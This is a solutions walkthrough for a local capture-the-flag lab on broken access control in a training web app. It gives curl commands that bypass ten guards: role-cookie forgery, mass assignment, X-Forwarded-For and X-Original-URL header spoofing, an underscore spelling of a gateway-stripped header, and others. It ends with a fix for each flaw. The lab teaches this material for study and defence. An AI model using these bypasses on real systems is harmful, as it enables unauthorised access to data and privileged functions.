# Solutions · Access control (Callsheet)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8180`

The commands need a volunteer's session. This joins as a new one and keeps the cookie (join in
the browser instead if you prefer, and put the value of your `cs_session` cookie in `S`):

```bash
B=http://127.0.0.1:8180
ME=player$RANDOM
S=$(curl -s -o /dev/null -c - $B/join -d "name=Player&username=$ME&password=Sunday-2026x" | awk '$6=="cs_session"{print $7}')
X=(-b "cs_session=$S")
```

| # | Challenge | What guards it | What is wrong with the guard |
|---|-----------|----------------|------------------------------|
| 1 | The page nobody links to | nothing | `/backstage/office-admin` is only "hidden" |
| 2 | The rota desk | the `cs_role` cookie | the client writes it |
| 3 | The props store | `clearance >= 3` | `PATCH /api/me` saves any field but four |
| 4 | Payroll | role `finance` | the redirect is sent, and so is the page |
| 5 | The lighting desk | role `manager` | only on `POST` |
| 6 | The till | the box-office network | the address is read from `X-Forwarded-For` |
| 7 | The vault | a path rule in the gateway | the portal routes on `X-Original-URL` |
| 8 | The green room | role `crew` | the last step of the promotion checks the `Referer` only |
| 9 | The company list | role `manager` on `/api/v2` | `/api/v1` is still there |
| 10 | The directors' office | `X-Forwarded-User` from the gateway | `X_Forwarded_User` is not stripped |

---

## 1 · The page nobody links to

```bash
curl -s $B/robots.txt
curl -s $B/backstage/office-admin | grep -o 'FLAG{[^}]*}'
```

## 2 · The rota desk

`/assets/app.js` lists `/rota/manage` among the rooms of a stage manager. The refusal says
"Your badge says: volunteer": the badge is the `cs_role` cookie.

```bash
curl -s -b "cs_session=$S; cs_role=manager" $B/rota/manage | grep -o 'FLAG{[^}]*}'
```

## 3 · The props store

The profile form sends `PATCH /api/me` with `name`, `phone` and `bio`. The record that comes
back also has `role` and `clearance`. The server saves every field except `id`, `username`,
`password` and `role`.

```bash
curl -s "${X[@]}" -X PATCH $B/api/me -H 'Content-Type: application/json' -d '{"clearance":3}'
curl -s "${X[@]}" $B/props | grep -o 'FLAG{[^}]*}'
```

## 4 · Payroll

```bash
curl -si $B/payroll | grep -iE '^HTTP|^Location|FLAG\{'
```

A 302 to `/login`, with the whole payroll page as its body. No session needed.

## 5 · The lighting desk

The form posts to `/lighting/override`, and a volunteer's `POST` gets a 403. The same address
with `GET` is not checked.

```bash
curl -s "${X[@]}" -X POST $B/lighting/override -o /dev/null -w '%{http_code}\n'
curl -s "${X[@]}" $B/lighting/override | grep -o 'FLAG{[^}]*}'
```

## 6 · The till

The refusal names the network: 10.13.0.0/24. The portal takes the first address in
`X-Forwarded-For` as yours.

```bash
curl -s "${X[@]}" -H 'X-Forwarded-For: 10.13.0.7' $B/boxoffice/till | grep -o 'FLAG{[^}]*}'
```

## 7 · The vault

`/vault/contracts` gets a bare 403 signed `lantern-gateway/1.4 (rule 12)`: the gateway refused,
by path. Every answer of the portal carries `Vary: X-Original-URL`.

```bash
curl -s "${X[@]}" -H 'X-Original-URL: /vault/contracts' $B/ | grep -o 'FLAG{[^}]*}'
```

## 8 · The green room

The handbook describes three screens. `/crew/promote` and `/crew/promote/confirm` check the
role. The third step is in `/assets/app.js`: `POST /crew/promote/done` with `username` and
`role=crew`. It only checks that the `Referer` is the confirmation screen.

```bash
curl -s "${X[@]}" -H "Referer: $B/crew/promote/confirm" -d "username=$ME&role=crew" $B/crew/promote/done -o /dev/null -w '%{http_code}\n'
curl -s "${X[@]}" $B/greenroom | grep -o 'FLAG{[^}]*}'
```

## 9 · The company list

Version 2 of the API answers 403 to a volunteer. Version 1 was never switched off, and it
checks nothing:

```bash
curl -s "${X[@]}" $B/api/v2/members
curl -s "${X[@]}" $B/api/v1/members | grep -B6 'FLAG{'
```

Version 1 also gives usernames and roles: the director is `mbeaumont`.

## 10 · The directors' office

`/office/season` wants an `X-Forwarded-User` header and says the gateway removes it from what
browsers send. It does, by exact name. The office reads headers the CGI way (capitals, dashes
as underscores), so `X_Forwarded_User` is the same header to the office and a different one to
the gateway.

```bash
curl -s -H 'X-Forwarded-User: mbeaumont' $B/office/season -o /dev/null -w '%{http_code}\n'
curl -s -H 'X_Forwarded_User: mbeaumont' $B/office/season | grep -o 'FLAG{[^}]*}'
```

The first request answers 401, because its header was removed on the way. The second gets in.

---

## The fix, in one line each

1: check the session and the role on every route. 2: keep the role on the server. 3: an allow
list of fields. 4: `exit` after the redirect. 5: check the route, not the verb. 6: read the
address from the connection, or only from a proxy you run. 7: authorise in the application,
and do not honour rewrite headers. 8: check the role on the step that writes. 9: retire old
versions, or put them behind the same check. 10: strip every spelling of the header at the
proxy, or sign what the proxy sends.
